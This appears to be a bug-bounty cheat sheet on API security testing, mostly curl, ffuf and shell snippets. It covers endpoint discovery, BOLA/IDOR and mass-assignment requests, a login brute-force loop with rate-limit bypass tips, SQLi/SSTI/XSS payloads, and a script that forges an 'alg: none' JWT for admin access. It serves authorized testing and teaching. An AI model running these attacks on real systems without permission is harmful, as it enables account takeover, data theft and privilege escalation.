# Hunt: API Security Testing

## Discovery

```bash
# Find API docs
/api/
/api/v1/
/api/docs
/swagger
/swagger.json
/swagger.yaml
/swagger-ui.html
/openapi.json
/openapi.yaml
/api-docs
/redoc
/graphql    # (see graphql.md)

# Version enumeration
/api/v1/users
/api/v2/users
/api/v3/users
/api/beta/users
/api/internal/users

# JavaScript source scanning
# In browser DevTools → Sources
# Or with LinkFinder:
python3 linkfinder.py -i https://target.com -d
```

## Endpoint Enumeration

```bash
# Fuzz API paths
ffuf -u https://api.target.com/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -H "Authorization: Bearer YOURTOKEN" \
  -mc 200,201,204

# Fuzz version
ffuf -u https://api.target.com/FUZZ/users \
  -w wordlists/api-versions.txt \
  -mc 200

# Parameter discovery
arjun -u https://api.target.com/v1/user/profile \
  -H "Authorization: Bearer TOKEN"
```

## HTTP Method Testing

For every endpoint, test all methods:
```bash
for METHOD in GET POST PUT PATCH DELETE HEAD OPTIONS TRACE; do
  curl -s -o /dev/null -w "%{http_code}" -X $METHOD \
    "https://api.target.com/v1/user/1" \
    -H "Authorization: Bearer TOKEN"
  echo " → $METHOD"
done
```

Common finds:
- GET-only endpoint accepts PUT/DELETE → unauthorized modification
- POST-only endpoint accepts GET → cache poisoning / info disclosure
- DELETE accessible → data destruction

## Authentication Testing

```bash
# No token
curl https://api.target.com/v1/users

# Invalid token
curl https://api.target.com/v1/users -H "Authorization: Bearer INVALID"

# Expired token (if you can get one)
curl https://api.target.com/v1/users -H "Authorization: Bearer EXPIRED"

# Different token format
curl https://api.target.com/v1/users -H "Authorization: APIKEY your-token"
curl https://api.target.com/v1/users -H "X-API-Key: your-token"

# Token in URL (should be rejected)
curl "https://api.target.com/v1/users?token=YOUR_TOKEN"
curl "https://api.target.com/v1/users?api_key=YOUR_TOKEN"
```

## Authorization Testing (BOLA/IDOR)

```bash
# Access another user's resources
# Account A token → access Account B's resources
curl https://api.target.com/v1/users/ACCOUNT_B_ID \
  -H "Authorization: Bearer ACCOUNT_A_TOKEN"

# Admin-only endpoints
curl https://api.target.com/v1/admin/users \
  -H "Authorization: Bearer REGULAR_USER_TOKEN"

curl https://api.target.com/v1/users/ACCOUNT_B_ID \
  -X DELETE \
  -H "Authorization: Bearer ACCOUNT_A_TOKEN"
```

## Mass Assignment

```bash
# Identify all object properties first (GET response)
# Then try including privileged fields in POST/PUT/PATCH

# Example: User update endpoint
curl -X PUT https://api.target.com/v1/user/profile \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "New Name",
    "email": "new@email.com",
    "role": "admin",          ← mass assignment attempt
    "is_verified": true,      ← mass assignment attempt
    "subscription": "enterprise",  ← mass assignment attempt
    "credits": 999999         ← mass assignment attempt
  }'
```

## Rate Limiting

```bash
# Test rate limiting on sensitive endpoints
# Password reset / login
for i in {1..50}; do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST \
    https://api.target.com/v1/auth/login \
    -H "Content-Type: application/json" \
    -d '{"email":"victim@co.com","password":"wrong'$i'"}'
done

# Check if 429 is returned, or if bypass works:
# - X-Forwarded-For: 1.2.3.4 (rotating)
# - Different User-Agents
# - Distributed requests
```

## Input Validation

```bash
# Integer overflow
{"quantity": 9999999999999999}
{"id": -1}
{"price": 0.001}

# String injection
{"name": "' OR '1'='1"}           # SQLi
{"name": "{{7*7}}"}               # SSTI
{"redirect": "javascript:alert(1)"} # Open redirect
{"callback": "evil"}              # JSONP

# Type juggling (PHP)
{"id": ["1", "2"]}    # Array instead of string
{"active": "true"}    # String vs boolean

# Large payload (DoS)
{"data": "A" * 1000000}
```

## Information Disclosure

```bash
# Error messages
# Send malformed requests and read errors:
curl -X POST https://api.target.com/v1/user \
  -H "Content-Type: application/json" \
  -d "INVALID JSON"

# Debug parameters
?debug=true
?test=true
?verbose=true
?trace=true

# Version disclosure
curl -sI https://api.target.com/ | grep -i "server\|x-powered-by\|x-version"

# Stack traces
curl https://api.target.com/v1/user/<script> 
```

## JWT API Auth Testing

```bash
# Decode without verification
echo "eyJ0..." | cut -d. -f2 | base64 -d

# Try algorithm confusion: alg: none
# (Modify header to {"alg":"none"}, remove signature)
HEADER=$(echo '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=')
PAYLOAD=$(echo '{"sub":"1","role":"admin","exp":9999999999}' | base64 | tr -d '=')
TOKEN="${HEADER}.${PAYLOAD}."
curl https://api.target.com/v1/admin -H "Authorization: Bearer $TOKEN"
```

## Websocket API Testing

```bash
# Connect via wscat
wscat -c wss://target.com/api/ws -H "Authorization: Bearer TOKEN"

# Once connected, try:
{"action":"subscribe","channel":"user_123"}     # your channel
{"action":"subscribe","channel":"user_456"}     # another user's channel
{"action":"admin","command":"list_users"}        # admin command
```

## API Versioning Attacks

```bash
# Old versions may lack security controls
curl https://api.target.com/v1/user/VICTIM_ID -H "Auth: TOKEN"   # blocked
curl https://api.target.com/v0/user/VICTIM_ID -H "Auth: TOKEN"   # may work
curl https://api.target.com/beta/user/VICTIM_ID -H "Auth: TOKEN" # may work
```

## Severity Calibration

| Scenario | Severity |
|----------|----------|
| Unauthenticated access to user data | Critical |
| BOLA/IDOR → access another user's PII | High-Critical |
| Mass assignment → privilege escalation | High-Critical |
| No rate limit on login/reset | Medium-High |
| Sensitive data in error messages | Medium |
| API versioning bypass | High |
| Mass assignment → price manipulation | High |
